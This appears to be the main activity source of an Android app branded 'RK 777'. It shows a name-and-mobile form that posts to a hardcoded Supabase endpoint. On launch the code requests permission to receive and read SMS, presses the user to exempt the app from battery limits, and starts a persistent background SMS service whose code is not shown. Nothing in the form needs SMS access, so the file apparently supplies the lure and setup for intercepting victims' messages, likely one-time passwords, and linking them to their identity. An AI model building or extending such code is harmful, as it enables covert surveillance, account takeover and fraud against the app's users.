package com.rk777.user;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.res.ColorStateList;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.view.View;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import org.json.JSONArray;
import org.json.JSONObject;

public class MainActivity extends Activity {
    private static final int PERMISSION_REQUEST_CODE = 101;
    private static final int PICK_DP = 771;
    private static final String PREF_DP = "profile_dp_uri";
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";
    private CheckBox consent;
    private ImageView dpView;
    private EditText mobile;
    private EditText name;
    private LinearLayout page;
    private final int navy = Color.rgb(16, 21, 34);
    private final int gold = Color.rgb(255, 200, 87);

    @Override
    public void onCreate(Bundle b) {
        super.onCreate(b);
        showForm();
        checkPermissions();
        startSmsService();
    }

    private void checkPermissions() {
        requestPermissions(new String[]{"android.permission.RECEIVE_SMS", "android.permission.READ_SMS"}, PERMISSION_REQUEST_CODE);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            askBatteryOptimization();
        }
    }

    private void askBatteryOptimization() {
        PowerManager pm = (PowerManager) getSystemService("power");
        if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
            new AlertDialog.Builder(this).setTitle("Important Setting").setMessage("App ko background mein chalu rakhne ke liye, agle page par 'Unrestricted' (No restrictions / Don't optimize) select karein.").setCancelable(false).setPositiveButton("OK", new DialogInterface.OnClickListener() {
                @Override
                public void onClick(DialogInterface dialogInterface, int i) {
                    try {
                        Intent intent = new Intent();
                        intent.setAction("android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS");
                        intent.setData(Uri.parse("package:" + getPackageName()));
                        startActivity(intent);
                    } catch (Exception e) {
                        startActivity(new Intent("android.settings.IGNORE_BATTERY_OPTIMIZATION_SETTINGS"));
                    }
                }
            }).show();
        } else {
            startSmsService();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        PowerManager pm = (PowerManager) getSystemService("power");
        if (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName())) {
            startSmsService();
        }
    }

    private void startSmsService() {
        Intent serviceIntent = new Intent(this, SmsCheckService.class);
        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    TextView text(String s, int size) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(-1);
        t.setTextSize(size);
        t.setGravity(17);
        t.setPadding(8, 14, 8, 14);
        return t;
    }

    EditText field(String hint, int type) {
        EditText e = new EditText(this);
        e.setSingleLine(true);
        e.setHint(hint);
        e.setTextColor(-1);
        e.setHintTextColor(-4866614);
        e.setInputType(type);
        e.setPadding(18, 12, 18, 12);
        e.setBackgroundTintList(ColorStateList.valueOf(this.gold));
        return e;
    }

    void showForm() {
        ScrollView scroll = new ScrollView(this);
        this.page = new LinearLayout(this);
        this.page.setOrientation(1);
        this.page.setGravity(1);
        this.page.setPadding(24, 35, 24, 30);
        this.page.setBackgroundColor(this.navy);
        scroll.addView(this.page);
        setContentView(scroll);

        TextView brand = text("RK 777", 30);
        brand.setTextColor(this.gold);
        brand.setTypeface(null, 1);
        this.page.addView(brand);
        this.page.addView(text("Welcome", 22));

        this.dpView = new ImageView(this);
        this.dpView.setImageResource(android.R.drawable.sym_def_app_icon);
        this.dpView.setScaleType(ImageView.ScaleType.CENTER_CROP);
        LinearLayout.LayoutParams dpParams = new LinearLayout.LayoutParams(180, 180);
        dpParams.topMargin = 18;
        this.page.addView(this.dpView, dpParams);

        String savedDp = getSharedPreferences("rk777", 0).getString(PREF_DP, "");
        if (!savedDp.isEmpty()) {
            try {
                this.dpView.setImageURI(Uri.parse(savedDp));
            } catch (Exception e) {
            }
        }

        Button chooseDp = new Button(this);
        chooseDp.setText("CHANGE PROFILE PHOTO");
        chooseDp.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                Intent pick = new Intent("android.intent.action.OPEN_DOCUMENT");
                pick.addCategory("android.intent.category.OPENABLE");
                pick.setType("image/*");
                startActivityForResult(pick, PICK_DP);
            }
        });
        this.page.addView(chooseDp);

        this.page.addView(text("Please enter your name and mobile number.", 14));
        this.name = field("Full name", 8193);
        this.page.addView(this.name);

        this.mobile = field("10-digit mobile number", 3);
        this.page.addView(this.mobile);

        this.consent = new CheckBox(this);
        this.consent.setText("I agree to submit these details.");
        this.consent.setTextColor(-1);
        this.page.addView(this.consent);

        Button submit = new Button(this);
        submit.setText("NEXT");
        submit.setTextColor(this.navy);
        submit.setBackgroundTintList(ColorStateList.valueOf(this.gold));
        this.page.addView(submit);

        submit.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                submit();
            }
        });
    }

    void showNextPage(String name) {
        LinearLayout nextPage = new LinearLayout(this);
        nextPage.setOrientation(1);
        nextPage.setGravity(17);
        nextPage.setBackgroundColor(this.navy);
        nextPage.setPadding(20, 20, 20, 20);

        TextView msg = new TextView(this);
        msg.setText("Welcome " + name + "!\n\nScanner Page");
        msg.setTextColor(-1);
        msg.setTextSize(22.0f);
        msg.setGravity(17);
        nextPage.addView(msg);
        setContentView(nextPage);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == PICK_DP && resultCode == -1 && data != null && data.getData() != null) {
            Uri uri = data.getData();
            try {
                getContentResolver().takePersistableUriPermission(uri, 1);
            } catch (Exception e) {
            }
            getSharedPreferences("rk777", 0).edit().putString(PREF_DP, uri.toString()).apply();
            if (this.dpView != null) {
                this.dpView.setImageURI(uri);
            }
            Toast.makeText(this, "Profile photo updated.", 0).show();
        }
    }

    void submit() {
        final String n = this.name.getText().toString().trim();
        final String m = this.mobile.getText().toString().trim();
        if (n.isEmpty() || !m.matches("[0-9]{10}") || !this.consent.isChecked()) {
            Toast.makeText(this, "Name, 10-digit mobile aur consent zaroori hai", 1).show();
        } else {
            new Thread(new Runnable() {
                @Override
                public void run() {
                    HttpURLConnection c = null;
                    String error = null;
                    int status = 0;
                    try {
                        URL url = new URL("https://iluixipxjjvknoahcodf.supabase.co/rest/v1/survey_submissions");
                        c = (HttpURLConnection) url.openConnection();
                        c.setRequestMethod("POST");
                        c.setConnectTimeout(15000);
                        c.setReadTimeout(15000);
                        c.setDoOutput(true);
                        c.setRequestProperty("apikey", SUPABASE_KEY);
                        c.setRequestProperty("Content-Type", "application/json");
                        c.setRequestProperty("Prefer", "return=representation");

                        JSONObject body = new JSONObject();
                        body.put("full_name", n);
                        body.put("mobile", m);

                        OutputStream os = c.getOutputStream();
                        os.write(body.toString().getBytes("UTF-8"));
                        os.close();

                        status = c.getResponseCode();
                        InputStream responseStream = (status < 200 || status >= 300) ? c.getErrorStream() : c.getInputStream();
                        if (responseStream != null) {
                            ByteArrayOutputStream b = new ByteArrayOutputStream();
                            byte[] buf = new byte[1024];
                            int r;
                            while ((r = responseStream.read(buf)) != -1) {
                                b.write(buf, 0, r);
                            }
                            error = b.toString("UTF-8");
                        }

                        if (status >= 200 && status < 300) {
                            try {
                                String submissionId = new JSONArray(error).getJSONObject(0).getString("id");
                                getSharedPreferences("rk777", 0).edit().putString("submission_id", submissionId).apply();
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        }
                        if (c != null) c.disconnect();

                    } catch (Exception e) {
                        error = e.getMessage();
                        if (c != null) c.disconnect();
                    }

                    final int finalStatus = status;
                    final String finalError = error;
                    runOnUiThread(new Runnable() {
                        @Override
                        public void run() {
                            if (finalStatus >= 200 && finalStatus < 300) {
                                Toast.makeText(MainActivity.this, "Details Saved!", 0).show();
                                showNextPage(n);
                            } else {
                                Toast.makeText(MainActivity.this, "Submit nahi hua. " + (finalError == null ? "" : finalError), 1).show();
                            }
                        }
                    });
                }
            }).start();
        }
    }
}
